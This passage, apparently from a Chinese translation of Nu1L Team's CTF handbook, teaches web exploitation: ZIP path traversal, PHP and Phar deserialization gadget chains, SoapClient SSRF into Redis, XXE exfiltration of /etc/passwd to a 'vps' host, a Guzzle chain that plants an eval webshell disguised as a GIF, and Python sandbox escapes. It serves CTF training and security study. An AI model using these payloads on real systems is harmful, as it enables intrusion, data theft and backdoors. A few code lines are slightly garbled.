在上述场景中，如果解压 ZIP 文件时解压出的文件名可以包含`../`字符，那么就可以遍历目录跳出上传目录。解压出的脚本文件将不会被`check_dir`删除。PHP 有两种常见的解压 ZIP 文件的方法，一种是 PHP 自带的扩展`ZipArchive`，另一种是第三方扩展`PclZip`。




首先，测试`ZipArchive`，构造一个包含`../`字符的压缩包，生成一个正常的压缩包，然后使用`010 editor`修改压缩包文件，如图 2.160 所示。
![](img/506531_1_En_2_Fig160_HTML.png)

图 2.160

010 editor

上传 ZIP 文件后，解压的文件仍然在随机目录中，未实现目录遍历，如图 2.161 所示。
![](img/506531_1_En_2_Fig161_HTML.png)

图 2.161

执行过程

在`/ext/zip/php_zip.c`文件中，`ZIPARCHIVE_METHOD(extractTo)`方法调用`php_zip_extract_file`方法来提取文件。

```c
static ZIPARCHIVE_METHOD(extractTo) {
    struct zip *intern;
    ...
    else { /* Extract all files */
        int filecount = zip_get_num_files(intern);
        if (filecount == -1) {
            php_error_docref(NULL, E_WARNING, "Illegal archive");
            RETURN_FALSE;
        }
        for (i = 0; i < filecount; i++) {
            char *file = (char*)zip_get_name(intern, i, ZIP_FL_UNCHANGED);
            if (!file || !php_zip_extract_file(intern, pathto, file, strlen(file))) {
                RETURN_FALSE;
            }
        }
    }
}

static int php_zip_extract_file(struct zip * za, char *dest, char *file, int file_len) {
    php_stream_statbuf ssb;
    ...
    /* Clean/normlize the path and then transform any path (absolute or relative)
       to a path relative to cwd (../../mydir/foo.txt > mydir/foo.txt) */
    virtual_file_ex(&new_state, file, NULL, CWD_EXPAND);
    path_cleaned = php_zip_make_relative_path(new_state.cwd, new_state.cwd_length);
    if(!path_cleaned) {
        return 0;
    }
}
```

在`php_zip_extract_file`方法中，首先使用`virtual_file_ex`来标准化路径，从注释中可以看到标准化的结果。然后调用`php_zip_make_relative_path`将路径处理为相对路径。

例如，压缩包包含`/../aaaaaaaaa.php`文件，该文件在`virtual_file_ex`方法中由`tsrm_realpath_r`处理后变为`/aaaaaaaaa.php`，然后由`php_zip_make_relative_path`处理为相对路径`aaaaaaaaa.php`，因此无法实现目录遍历。但是，`virtual_file_ex`在 Windows 下的处理与 Linux 不同。在 Windows 中不使用`tsrm_realpath_r`方法处理路径，因此该方法在 Windows 下可以使用。完整的代码可以在`zend/zend_virtual_cwd.c`文件中查看。

另一种解压 ZIP 的方式是`PclZip`没有标准化路径，因此可以实现目录遍历。测试代码如图 2.162 所示。
![](img/506531_1_En_2_Fig162_HTML.png)

图 2.162

PHP 代码

```php
function privDirCheck($p_dir, $p_is_dir=false) {
    $v_result = 1;
    // ----- Remove the final '/'
    if (($p_is_dir) && (substr($p_dir, -1)=='/')) {
        $p_dir = substr($p_dir, 0, strlen($p_dir)-1);
    }
    // ----- Check the directory availability
    if ((is_dir($p_dir)) || ($p_dir == "")) {
        return 1;
    }
    // ----- Extract parent directory
    $p_parent_dir = dirname($p_dir);
    // ----- Just a check
    if ($p_parent_dir != $p_dir) {
        // ----- Look for parent directory
        if ($p_parent_dir != "") {
            if (($v_result = $this->privDirCheck($p_parent_dir)) != 1) {
                return $v_result;
            }
        }
    }
}
```

使用`PclZip`构造压缩包时，需要注意包中的第一个文件应该是普通文件。如果第一个文件是目录，在 Linux 下遍历文件将失败。主要原因是当文件写入临时目录时，会使用`privDirCheck`方法判断目录是否存在，如果不存在，则递归创建目录。

假设生成的临时目录是`dd409260aea46a90e61b9a69fb9726ef`，压缩包中的第一个文件是`/../../a.php`。开始进入`privDirCheck`方法进行目录检测和创建过程。因为`dd409260aea46a90e61b9a69fb-9726ef`目录不存在。在 Linux 下，不存在的目录无法遍历，因此该方法将返回 false。

`is_dir('./upload/dd409260aea46a90e61b9a69fb9726ef/../..')`

`privDirCheck`方法的流程如下：

*   <1> `is_dir('./upload/dd409260aea46a90e61b9a69fb9726ef/../..')` 返回 false，获取父目录`./upload/dd409260aea46a90e61b9a69fb9726ef/..`并调用`privDirCheck`方法。

*   <2> `is_dir('./upload/dd409260aea46a90e61b9a69fb9726ef/..')` 仍然返回 false，获取父目录`./upload/dd409260aea46a90e61b9a69fb9726ef`，调用`privDirCheck`方法。

*   <3> `is_dir('./upload/dd409260aea46a90e61b9a69fb9726ef')` 仍然返回 false，获取父目录`./upload`，调用`privDirCheck`方法。

*   <4> `is_dir('./upload')`，目录存在，返回 true，然后开始递归创建不存在的子目录。

*   <5> `mkdir('./upload/dd409260aea46a90e61b9a69fb9726ef')`，成功创建了`dd40……`目录。

*   <6> `mkdir('./upload/dd409260aea46a90e61b9a69fb9726ef/..')`，目录遍历成功，实际执行的是`mkdir('./upload')`。因为 upload 目录已经存在，所以抛出错误并返回错误号，最终导致从压缩包中提取文件失败。

总之，如果需要压缩的第一个文件是普通文件，先创建一个临时目录，后续的文件目录遍历就不会有问题。当然，即使在 Windows 下目录不存在，也可以遍历目录，因此无需考虑此问题。

构造一个包含特殊文件的压缩包用于上传，如图 2.163 所示，最终实现了漏洞利用，如图 2.164 所示。
![](img/506531_1_En_2_Fig163_HTML.png)

图 2.163

010 editor

![](img/506531_1_En_2_Fig164_HTML.png)

图 2.164

执行过程

© 作者，根据与 Springer Nature Singapore Pte Ltd.的独家许可，2022
Nu1L Team
CTFers 手册
[`doi.org/10.1007/978-981-19-0336-6_3`](https://doi.org/10.1007/978-981-19-0336-6_3)

# 3. 高级 Web 挑战

Nu1L Team^(1  )(1)Nu1L Team，中国上海

前两章侧重于传统的 Web 漏洞。本章主要从 PHP 和 Python 的语言特性出发，介绍这两种主流 Web 语言在 CTF 竞赛中的常见漏洞，即反序列化漏洞和 Python 安全问题。同时，介绍了与密码学相关的 Web 漏洞和 Web 逻辑漏洞，以便读者对 Web 方向的漏洞有更全面的了解。

## 3.1 反序列化漏洞

在各种语言中，将对象的状态信息转换为可以存储或传输的东西的过程是序列化，而序列化的逆过程是反序列化，主要是为了便于对象的传输，序列化的字符串通过文件、网络等方式传输，最终可以通过反序列化访问之前的对象。




序列化函数存在于多种语言中，例如 Python、Java、PHP、.NET 等。PHP 反序列化在 CTF 中很常见，因为 PHP 提供了丰富的魔术方法，并且使用了自动加载类，便于构造 EXP。作为目前最流行的 Web 知识点，本节将通过一些案例，逐步介绍 PHP 序列化漏洞，让读者对 PHP 反序列化漏洞有更深入的理解。

### 3.1.1 PHP 反序列化

本节介绍 PHP 反序列化的基础知识以及利用它的常用技巧。当然，这些不仅在 CTF 竞赛中常见，对于代码审计也至关重要。以下是 PHP 序列化后的基本类型表示。

*   布尔值 (`bool`)：`b:value` => `b:0`。

*   整数类型 (`int`)：`i:value` => `i:1`。

*   字符串类型 (`str`)：`s:length: "value";` => `s:4:"aaaa"`。

*   数组类型 (`array`)：`a:<length>:{key, value pairs};` => `a:1:{i:1;s:1:"a"}`。

*   对象：`O:<class_name_length>:`。

*   NULL 类型：`N`。

最终序列化数据的数据格式如下：`<class_name>:<number_of_properties>:{<properties>};`。以下是一个简单的例子来解释反序列化。序列化前的对象如下：
```php
class person{
    public $name;
    public $age=19;
    public $sex;
}
```
通过 `serialize()` 函数序列化：
```
O:6:"person":3:{s:4:"name";N;s:3:"age";i:19;s:3:"sex";N;}
```

其中 `O` 表示这是一个对象，`6` 表示对象名称的长度，`person` 是序列化的对象名称，`3` 表示对象中有三个属性。第一个属性 `s` 是字符串，`4` 是属性名的长度。属性名是 `name`，其值是 `N`（null）。第二个属性是 `age`，其值是整数类型的 `19`；第三个属性 `sex` 也是 null。

那么问题来了，如何利用反序列化进行攻击？PHP 中有魔术方法，PHP 会自动调用它们，但有调用条件，例如，`__destruct` 在对象销毁时被调用。通常，PHP 在块执行结束时进行垃圾回收，这会销毁对象，然后自动触发 `__destruct` 魔术方法。如果魔术方法中仍然包含一些恶意代码，就可以完成攻击。

常见的魔术方法触发方式如下：

*   当对象被创建时：`__construct`。

*   当对象被销毁时：`__destruct`。

*   当对象被用作字符串时：`__toString`。

*   在序列化对象之前调用（其返回值需要是一个数组）：`__sleep`。

*   在通过反序列化恢复对象之前调用：`__wakeup`。

*   当调用对象中不存在的方法时自动调用：`__call`。

*   从不可访问的属性读取数据：`__get`。

以下是一些常见的反序列化挖掘利用方式的介绍。

#### 3.1.1.1 常见反序列化

PHP 代码如下：
```php
<?php
class test{
    function __destruct() {
        echo "destruct... <br>";
        eval($_GET['cmd']);
    }
}
unserialize($_GET['u']);
?>
```
这段代码存在于 `test` 类中，其中的 `__destruct` 魔术函数也包含了 `eval($_GET['cmd'])` 代码，然后通过参数 `u` 接收序列化字符串。因此，你可以利用 `__destruct` 在对象销毁时自动调用此方法，然后通过 `cmd` 参数传入 PHP 代码，从而实现任意代码执行。

在利用程序中，首先定义 `test` 类，然后实例化它，接着序列化输出字符串，会将代码保存为 PHP 文件，浏览器访问可以显示序列化字符串，即 `O:4:"test":0:{}`。代码如下：
```php
<?php
class test{}
$test = new test;
echo serialize($test);
?>
```
将 `u` 参数传递给 `O:4:"test":0:{}`，将 `cmd` 参数传递给 `system("whoami")`，即最后的代码将执行 `system()` 来调用 `whoami` 命令。

利用结果如图 3.1 所示。
![Fig. 3.1 Result](img/506531_1_En_3_Fig1_HTML.png)

图 3.1 结果

有时我们会遇到魔术方法中没有可利用的代码，即没有 `eval($_GET['CMD'])`，但有代码调用另一个类的方法，我们可以寻找其他具有同名方法的类。例如，图 3.2 显示了存在漏洞的代码。
![Fig. 3.2 PHP code](img/506531_1_En_3_Fig2_HTML.png)

图 3.2 PHP 代码

上述代码中存在一个正常类和一个名为 `evil` 的恶意类。可以发现，正常调用 `lemon` 类会创建一个正常实例，并在 `destruct` 中调用正常实例的 `action` 方法。如果将 `$this->ClassObj` 替换为 `evil` 类，那么在调用 `action` 方法时，就会调用 `evil` 的 `action` 方法，从而进入 `eval($this->data)` 语句，导致任意代码执行。

在 Exploit 构造中，我们可以在 `__construct` 中将 `Classobj` 更改为 `evil` 类，并将 `evil` 类的私有属性 `data` 赋值为 `phpInf()`。构造的 Exploit 如图 3.3 所示。
![Fig. 3.3 PHP code](img/506531_1_En_3_Fig3_HTML.png)

图 3.3 PHP 代码

如果将其保存为 PHP 文件并访问，你会得到一串字符：
```
O:5:"lemon":1:{s:11:"*ClassObj";O:4:"evil":1:{s:10:"evildata";s:10:"phpinfo();";}}}
```
注意，由于 `ClassObj` 是受保护的，它由 `"%00*%00"` 表示，而 `"%00"` 是一个不可见字符，在构造利用时尝试使用 `urlencode` 后的字符串以避免遗漏 `"%00"`。

最终，利用生成的利用代码，可以执行 `phpinfo` 代码，结果如图 3.4 所示。
![Fig. 3.4 Result](img/506531_1_En_3_Fig4_HTML.png)

图 3.4 结果

#### 3.1.1.2 原生类利用

实际挖掘过程中经常会遇到没有合适的利用链，这就需要使用 PHP 自身的原生类。

*   1.`__call` 方法

`__call` 魔术方法在调用不存在的类方法时被触发。该方法有两个参数，第一个参数自动赋值为不存在的方法名，第二个参数接收来自不存在方法的参数。例如，PHP 代码如下：
```php
<?php
$rce = unserialize($_REQUEST['u']);
echo $rce->notexist();
?>
```
通过 `unserialize` 将类反序列化为对象并调用该类的 `notexist` 方法，将触发 `__call` 魔术方法。

PHP 中内置类 `SoapClient::__Call` 的存在，使得当存在一个执行 `__call` 的魔术方法时，可以进行 SSRF 攻击，利用代码见 Exploit。

Exploit 生成（适用于 PHP 5/7）。
```php
<?php
serialize(new SoapClient(null, array('uri' => 'http://vps/', 'location' => 'http://vps/aaa')));
?>
```
将 `URI` 设置为你的 VPS 服务器地址，然后将 `location` 设置为 `http://vps/aaa`。上面生成的字符串通过 `unserialize()` 函数反序列化，然后调用一个不存在的方法，导致 SSRF 攻击，如图 3.5 所示。
![Fig. 3.5 Result](img/506531_1_En_3_Fig5_HTML.png)

图 3.5 结果

图 3.5 显示了一个 Soap 请求，但只有一个 HTTP 请求。当然，可以使用 CRLF 进行进一步利用。通过 `'uri'=>'http://vps/i am here/'` 注入换行符。可以使用以下代码触发 CRLF 漏洞：
```php
<?php
$poc = "i am evil string...";. ;
$target = "http://www.nu1l.com:5555/";
$b = new SoapClient(null,array('location' => $target, 'uri' => 'hello^^'. $poc.'^^^hello'));
$aaa = serialize($b);
$aaa = str_replace('^^', "\n\r", $aaa);
echo urlencode($aaa);
?>
```
如图 3.6 所示，CRLF 字符已将 "i am evil string" 字符串放置在新行上。
![Fig. 3.6 Result](img/506531_1_En_3_Fig6_HTML.png)

图 3.6 结果




这转化为以下两种攻击类型。

1.  (1)

    构造 POST 数据包以攻击内网 HTTP 服务。

这里的问题在于，`Soap`的默认头部包含`Content-Type: text/xml`，但你可以通过`User-Agent`注入数据来覆盖`Content-Type`，最终`data=abc`之后的数据会被容器忽略。构造 POST 数据包的结果如图 3.7 所示。

1.  (2)

    构造任意 HTTP 头部以攻击其他内网服务（`Redis`）

例如，注入`Redis`命令。`CONFIG SET dir /root/`![](img/506531_1_En_3_Fig7_HTML.png)

图 3.7

结果

如果`redis`没有授权策略，此命令将被执行。当然，也可以通过写入`crontab`文件来植入后门。`redis`攻击的结果如图 3.8 所示。![](img/506531_1_En_3_Fig8_HTML.png)

图 3.8

结果

由于`Redis`在接收命令时比较宽松，即逐行解析 HTTP 请求头，因此图 3.8 中的`config set dir /root/`将作为`Redis`命令被执行。

*   2._ _toString

当对象被当作字符串处理时，`__toString`会自动触发。
```php
echo unserialize($_REQUEST['u']);
```
漏洞利用生成（适用于 PHP 5/7）。
```php
echo urlencode(serialize(new Exception("<script>alert(/hello wolrd/)</script>")));
```
使用`Exception`类是因为它不过滤错误消息，导致最终反序列化后网页中出现 XSS。在构造漏洞利用生成时，XSS 代码可以作为`Exception`类的参数。

`Exception`被`echo`反序列化，报告错误，并将 XSS 代码输出到网页。最终的触发结果如图 3.9 所示。![](img/506531_1_En_3_Fig9_HTML.png)

图 3.9

结果

*   3._ _construct

通常，在反序列化中无法触发`__construct`魔术方法，但在开发者调整后，实例化任何类是可能的。例如，你可以通过在代码中添加`call_user_func_array`调用并禁止调用其他类的方法来初始化任何类，以调用构造函数（案例可参考[`​5haked.​blogspot.​jp/​2016/​10/​how-i-hacked-pornhub-for-fun-and-profit.​html?​m=​1`](https://5haked.blogspot.jp/2016/10/how-i-hacked-pornhub-for-fun-and-profit.html?m=1)），`SimpleXMLElement`的使用可以在 PHP 的原生类中找到。你可以在网站上找到`SimpleXMLElement`类的描述：`SimpleXMLElement::__construct (string $data[, int $options = 0 [, bool $data_is_url = false [, string $ns = ""[, bool $is_prefix = false ]]]])` 通常进行以下调用：`new SimpleXMLElement('https://vps/xxe_evil', LIBXML_NOENT, true);` 请注意，在 Libxml 2.9 之后，默认情况下不允许解析外部实体，但可以通过设置参数`LIBXML_NOENT`来启用。`xxe_evil`的内容见图 3.10。![](img/506531_1_En_3_Fig10_HTML.png)

图 3.10

`xxe_evil`的内容

攻击分为两个 XML 文件。`xxe_evil`加载远程的`xxe_read_passwd`文件，`xxe_read_passwd`通过 PHP 伪协议加载`/etc/passwd`文件，然后对文件内容进行 Base64 编码。最后，通过将其拼接到 HTTP 请求中，将目标文件的内容带出。

这意味着也可以通过反序列化漏洞获取`/etc/passwd`信息，如图 3.11 所示。![](img/506531_1_En_3_Fig11_HTML.png)

图 3.11

结果

#### 3.1.1.3 Phar 反序列化

2017 年，第一个`Phar`反序列化挑战出现在 Hitcon。2018 年，Blackhat 提出了`Phar`反序列化，并进行了进一步探索。2019 年，发布了各种`Phar`相关的挑战。`Phar`可以被反序列化，是因为在`phar_parse_metadata`用于解析元数据时调用了`php_var_unserialize`，如图 3.12 所示。![](img/506531_1_En_3_Fig12_HTML.png)

图 3.12

`phar`可以被反序列化的原因

生成`Phar`包的代码如图 3.13 所示。请注意，`php.ini`中的`phar.readonly`选项需要设置为`Off`。![](img/506531_1_En_3_Fig13_HTML.png)

图 3.13

PHP 代码

使用 WinHEX 编辑器编辑`Phar`包后，可以看到反序列化字符串内容存在于文件中，如图 3.14 所示。![](img/506531_1_En_3_Fig14_HTML.png)

图 3.14

`phar`的内容

那么，如何触发`Phar`反序列化呢？`Phar`是 PHP 中的一个伪协议，最常用的伪协议是一些文件操作函数，例如`fopen()`、`copy()`、`file_exists()`、`filesize()`等。当然，更深入地看，PHP 核心代码中的`*_php_stream_open_wrapper_ex`函数，它是 PHP 中更多函数的包装器，允许更多函数支持包装协议，例如`getimagesize`、`get_meta_tags`、`imagecreatefromgif`等。通过传递`phar:///var/www/html/1.phar`可以触发反序列化。

例如，通过`file_exists("phar://. /demo.phar")`触发`phar`反序列化，结果如图 3.15 所示。![](img/506531_1_En_3_Fig15_HTML.png)

图 3.15

结果

#### 3.1.1.4 技巧与窍门

反序列化中使用的一些技术更为常用，但目前很难想出一个纯粹的测试，更多是以组合的形式加入构造利用链。

*   1._ _wakeup 失败：CVE-2016-7124

此问题主要是由于`__wakeup`的设计缺陷，它绕过了可能的限制并触发了可能影响 PHP 5 至 5.6.25 和 PHP 7 至 7.0.10 版本的漏洞。

原因：当属性数量不正确时，`process_nested_data`将返回 0，这将导致`call_user_function_ex`函数不被执行，因此 PHP 中不会调用`__wakeup( )`。

具体代码见图 3.16。![](img/506531_1_En_3_Fig16_HTML.png)

图 3.16

具体代码

你可以使用图 3.17 中的代码进行本地测试，输入`O:4:"demo":1:{s:5:"demoa";a:0:{}}`。![](img/506531_1_En_3_Fig17_HTML.png)

图 3.17

PHP 代码

如你所见，图 3.18 触发了`wakeup`中的代码。![](img/506531_1_En_3_Fig18_HTML.png)

图 3.18

结果

当更改`demo`后的属性数量为 2 时（见图 3.19）。`O:4:"demo":2:{s:5:"demoa";a:0:{}}`![](img/506531_1_En_3_Fig19_HTML.png)

图 3.19

结果

如你所见，“i am wakeup”消失了，证明唤醒没有被触发。

这个技巧最经典的现实世界案例是 SugarCRM V6.5.23 反序列化漏洞，其中反序列化被`wakeup`限制。从图 3.20 中的`__wakeup`代码可以看出，它清除了所有属性并抛出错误，这也限制了`__destruct`的执行。然而，通过更改属性数量来停用`__wakeup`后，我们可以使用`destruct`写入文件。SugarCRM 的代码见图 3.20。![](img/506531_1_En_3_Fig20_HTML.png)

图 3.20

PHP 代码

*   2\. 绕过反序列化正则。



参见图 3.21 中的代码，该代码在使用正则表达式 `"/[oc]:\d+:/i"` 执行反序列化时，拦截了这些类型的反序列化字符。`O:4:"demo":1:{s:5:"demoa";a:0:{}}` ![](img/506531_1_En_3_Fig21_HTML.png)

图 3.21

PHP 代码

这是最常见的反序列化形式之一，那么我们如何绕过它呢？通过分析 PHP 的 `unserialize()` 函数，发现 PHP 最终使用 `php_var_unserialize` 进行解析，代码如图 3.22 所示。![](img/506531_1_En_3_Fig22_HTML.png)

图 3.22

PHP 代码

上述代码主要解析 `"'O':" 语句段，跳转到 `yy17`，并且还会有一个 "+" 判断。因此，如果你输入 `"O:+4:"demo":1:{s:5:"demoa";a:0:{}}"`，你可以看到当 `"'O':" 后面跟着 "+" 时，它会从 `yy17` 跳转到 `yy19`，然后继续判断 "+" 后面的数字，这意味着它支持用 "+" 来表示数字，从而绕过上述规律。

*   3. 反序列化字符逃逸

这里的技巧来自漏洞案例 Joomla RCE (CVE-2015-8562)，这是一个当序列化字符串数据未被过滤函数正确处理并最终被反序列化时发生的漏洞。那么，这会导致什么问题呢？我们知道，当 PHP 序列化数据时，如果要序列化的数据是字符串，它会保留字符串的长度并将长度写入序列化数据中。然后反序列化时按长度读取，底层 PHP 实现以 ";" 分隔，以 "}" 终止。类中不存在的属性也会被反序列化，这里就出现了逃逸问题，从而导致对象注入。下面是一个演示示例，代码如图 3.23 所示。![](img/506531_1_En_3_Fig23_HTML.png)

图 3.23

PHP 代码

阅读代码，你可以看到这里正确的结果应该是 `"a:2:{i:0;s:5:"apple";i:1;s:6:"orange";}"`。当你将数组中的范围更改为 `rangex` 时，结果变为 `"a:2:{i:0;s:5:"apple";i:1;s:7:"orangehi";}"`，这比原始序列化数据的长度长一个字符，但实际上长了两个字符，这肯定会导致反序列化失败。假设我们利用过滤函数将一个字符变成两个字符的能力来逃逸字符串的范围，从而注入我们想要修改的属性，最终我们能够反序列化该属性。

假设有效载荷是 `"";i:1;s:8:"scanfsec";}"`，长度为 22，需要用 22 个 x 来填充以逃逸我们有效载荷的长度，参见图 3.24。![](img/506531_1_En_3_Fig24_HTML.png)

图 3.24

结果

*   4. Session 反序列化

PHP 默认有几种 session 处理器：`php`、`php_binary`、`php_serialize`（处理方式参见图 3.25）和 `wddx`（但需要安装扩展，很少见，此处不作解释）。请注意，这些处理器首先序列化数据，然后将数据存储到适当的位置。当需要值时，首先进行反序列化。![](img/506531_1_En_3_Fig25_HTML.png)

图 3.25

Session 处理器

`php` 处理器（PHP 默认处理）。`l3m0n|s:1:"a";` `php_serialize` 处理器。`a:1:{s:5:"l3m0n";s:1:"a";}` 当读取和保存之间存在差异时，处理器会引发异常。你可以看到，`php_serialize` 注入的 `stdClass` 字符串在 `php` 处理下变成了一个 `stdClass` 对象，与图 3.26 相比。“，然后在 `php` 处理下读取它，它将有 `"a:2:{s:20:"` 作为键，后面跟着 `"O:8:"stdClass":0:{}"` 作为值进行反序列化。![](img/506531_1_En_3_Fig26_HTML.png)

图 3.26

比较

现实案例是在 Joomla 1.5 - 3.4 中发现的漏洞。你可以看到，在 PHP 核心 `php` 处理器中，序列化时以 "|"（竖线）作为边界，如图 3.27 所示。![](img/506531_1_En_3_Fig27_HTML.png)

图 3.27

PHP 处理器在序列化时以 "|"（竖线）作为边界

然而，Joomla 实现了自己的 session 模块，它保存为 "键名 + 竖线 + 由 `serialize()` 函数反序列化的值"，这会导致问题，因为它没有正确处理竖线边界。

*   5. PHP 引用

挑战存在于 `just4fun` 类中，该类具有 `enter` 和 `secret` 属性。由于 `$secret` 未知，如何突破 `$o->secret === $o->enter` 的判断？挑战代码如图 3.28 所示。由于 PHP 中存在引用，用 "&" 表示。`"&$a"` 表示引用 `"$a"` 的值，即 `"$a"` 在内存中的值是指向变量的地址，在序列化字符串中引用类型用 `R` 表示。解决方案如图 3.29 所示。![](img/506531_1_En_3_Fig28_HTML.png)

图 3.28

PHP 代码

![](img/506531_1_En_3_Fig29_HTML.png)

图 3.29

PHP 代码

在初始化时，使用 "&" 将 `enter` 指向 `secret` 的地址，并生成利用字符串。`O:8:"just4fun":2:{s:5:"enter";N;s:6:"secret";R:2;}` 你可以看到利用是 `"s:6:"secret";R:2"`，这意味着两个属性的值通过引用是相同的值。解决方案的结果如图 3.30 所示。![](img/506531_1_En_3_Fig30_HTML.png)

图 3.30

结果

*   6. 异常绕过

有时你可能会遇到抛出的问题，因为下面的代码由于异常而无法执行，参见图 3.31。![](img/506531_1_En_3_Fig31_HTML.png)

图 3.31

PHP 代码

在类 `B` 中，`__destruct` 输出全局标志变量，反序列化语句在 `throw` 之前。通常，会报告 `__destruct` 不会执行，因为使用了 `throw` 抛出异常。但是通过将属性更改为 `"O:1:"B":1:{1}"`，错误被解析，并且由于类名正确，调用了该类名的 `__destruct`，从而在 `throw` 之前执行了 `__destruct`。

### 3.1.2 案例研究

前面描述了 PHP 反序列化漏洞中的各种技术，然后在解决挑战的实际过程中，经常会出现一些现实中的反序列化漏洞，例如 Laravel 反序列化、Thinkphp 反序列化和一些第三方反序列化问题，这里以第三方库 Guzzle 为例。Github 上对 `6.0.0 <= 6.3.3+` 中的一个任意文件写入漏洞也给予了大量关注。至于 Guzzle 如何构建其环境，此处不作详细介绍，读者可自行查阅。

以下是对该漏洞的解释，假设存在一个任意图像文件上传和一个具有受控参数的任意文件读取（例如 `readfile`）。那么，如何获得权限呢？



首先，以下代码存在于 `guzzle/src/Cookie/FileCookieJar.php` 中。

```php
namespace GuzzleHttp\Cookie;

class FileCookieJar extends CookieJar
{
    ...
    public function __destruct()
    {
        $this->save($this->filename);
    }
    ...
}
```

`save()` 函数定义如下。

```php
public function save($filename)
{
    $json = [];
    foreach ($this as $cookie) {
        if (CookieJar::shouldPersist($cookie, $this->storeSessionCookies)) {
            $json[] = $cookie->toArray();
        }
    }
    $jsonStr = \GuzzleHttp\json_encode($json);
    if (false === file_put_contents($filename, $jsonStr)) {
        throw new \RuntimeException("Unable to save file {$filename}");
    }
}
```

可以发现，在第二个 `if` 判断中存在一个任意文件写入漏洞，其文件名和内容均可控；接着来看第一个 `if` 判断中的 `shouldPersist()` 函数。

```php
public static function shouldPersist(SetCookie $cookie, $allowSessionCookies = false)
{
    if ($cookie->getExpires() || $allowSessionCookies) {
        if (! $cookie->getDiscard()) {
            return true;
        }
    }
    return false;
}
```

我们需要使 `$cookie->getExpires()` 为真，且 `$cookie->getDiscard()` 为假或空值。这两个函数定义如下。

```php
public function getExpires()
{
    return $this->data['Expires'];
}

public function getDiscard()
{
    return $this->data['Discard'];
}
```

接下来看 `$json[] = $cookie->toArray()`。

```php
public function toArray()
{
    return array_map(function (SetCookie $cookie) {
        return $cookie->toArray();
    }, $this->getIterator()->getArrayCopy());
}
```

`SetCookie` 中的 `toArray()` 返回所有数据，如下所示。

```php
public function toArray()
{
    return $this->data;
}
```

因此，最终的利用代码如下。

```php
<?php
require __DIR__ . '/vendor/autoload.php';

use GuzzleHttp\Cookie\FileCookieJar;
use GuzzleHttp\Cookie\SetCookie;

$obj = new FileCookieJar('/var/www/html/shell.php');
$payload = "<?php @eval($_POST['poc']); ?>";
$obj->setCookie(new SetCookie([
    'Name' => 'foo',
    'Value' => 'bar',
    'Domain' => $payload,
    'Expires' => time()
]));

$phar = new Phar("phar.phar");
$phar->startBuffering();
$phar->setStub("GIF89a" . " <?php __HALT_COMPILER(); ?>");
$phar->setMetadata($obj);
$phar->addFromString("test.txt", "test");
$phar->stopBuffering();
rename('phar.phar', '1.gif');
```

然后将生成的 `1.gif` 上传到目标服务器，并使用 Phar 协议触发反序列化。

## 3.2 Python 中的安全问题

由于 Python 非常易于快速实现各种功能，它正变得越来越流行。同时，由于 Python 的特性，如反序列化和 SSTI 非常有趣，CTF 竞赛开始考察对 Python 特性的利用。本节将介绍 CTF 竞赛中 Python 题目的常见考点，并介绍绕过相关过滤器以触发漏洞的方法。通过代码或示例进行分析，帮助读者快速发现并利用 Python 代码中的漏洞。由于 Python 2 和 Python 3 在部分功能上存在差异，实现方式可能略有不同。下文除非特别说明，相关漏洞的原理在 Python 2 和 Python 3 中没有区别。

### 3.2.1 沙箱逃逸

在 CTF 中，有一类题目要求用户向服务器提交一段代码并由服务器执行，同时参赛者也会以各种方式过滤各种高风险库、关键字等。对于这类题目，我们根据过滤级别从低到高，逐一介绍绕过它们的思路。

#### 3.2.1.1 关键字过滤

关键字过滤是最简单的过滤形式，例如过滤 `ls` 或 `system`。Python 是一种动态语言，灵活且易于绕过。例如：

```python
>>> import os
>>> os.system("ls")
>>> os.system("l" + "s")
>>> getattr(os, "sys" + "tem")("ls")
>>> os.__getattribute__("system")("ls")
```

对于字符串，我们还可以添加拼接、倒序或 base64 编码。

#### 3.2.1.2 Import 导入

在 Python 中，使用特定模块最常见的方法是显式导入，因此在许多情况下 `import` 也会被过滤。然而，有几种导入方式，你需要逐一尝试。

```python
>>> import os
>>> __import__("os")
<module 'os' from '/usr/local/Cellar/python@2/2.7.15/Frameworks/Python.framework/Versions/2.7/lib/python2.7/os.pyc'>
>>> import importlib
>>> importlib.import_module("os")
<module 'os' from '/usr/local/Cellar/python@2/2.7.15/Frameworks/Python.framework/Versions/2.7/lib/python2.7/os.pyc'>
```

或者，如果你能控制 Python 代码并在指定目录中写入指定名称的 Python 文件，你或许可以覆盖沙箱中要调用的模块。例如，当我们在当前目录写入 `random.py` 并在 Python 中执行 `import random` 时，导入的就是我们的代码。例如：

```python
>>> import random
fake random
```

这是 Python 导入模块的顺序，Python 搜索模块的顺序也可以通过 `sys.path` 查看。如果我们能控制这个变量，就可以轻松覆盖内置模块。通过修改这个路径，我们可以改变 Python 在导入模块时的搜索顺序，从而通过首先在我们能控制的路径中找到代码来绕过沙箱。例如：

```python
>>> sys.path[-1]
'/usr/local/Cellar/protobuf/3.5.1_1/libexec/lib/python2.7/site-packages'
>>> sys.path.append("/tmp/code")
>>> sys.path[-1]
'/tmp/code'
```

除了 `sys.path`，`sys.modules` 是另一个与加载模块相关的对象，包含自 Python 开始运行以来导入的所有模块。如果将某些模块从其中设置为 `None`，它们就无法再次导入。例如：

```python
>>> sys.modules
{'google': <module 'google' (built-in)>, 'copy_reg': <module 'copy_reg' from '/usr/local/Cellar/python@2/2.7.15/Frameworks/Python.framework/Versions/2.7/lib/python2.7/copy_reg.pyc'>, 'sre_compile': <module 'sre_compile' from '/usr/local/Cellar/python@2/2.7.15/Frameworks/Python.framework/Versions/2.7/lib/python2.7/sre_compile.pyc'>...}
```

如果你将模块从 `sys.modules` 中排除，它就完全不可用了。然而，可以观察到其值都是路径，因此你可以手动将路径放回去，然后就可以利用它们了。

```python
>>> sys.modules["os"]
<module 'os' from '/usr/local/Cellar/python@2/2.7.15/Frameworks/Python.framework/Versions/2.7/lib/python2.7/os.pyc'>
>>> sys.modules["os"] = None
>>> import os
Traceback (most recent call last):
  File "<stdin>", line 1, in <module>
ImportError: No module named os
>>> __import__("os")
Traceback (most recent call last):
  File "<stdin>", line 1, in <module>
ImportError: No module named os
>>> sys.modules["os"] = "/usr/local/Cellar/python@2/2.7.15/Frameworks/Python.framework/Versions/2.7/lib/python2.7/os.pyc"
>>> import os
```

类似地，将此值设置为可控模块可以导致任意代码执行。

如果可控文件是 ZIP 文件，你也可以使用 `zipimport.zipimporter` 来实现上述效果，此处不再赘述。

#### 3.2.1.3 使用继承等方法查找对象

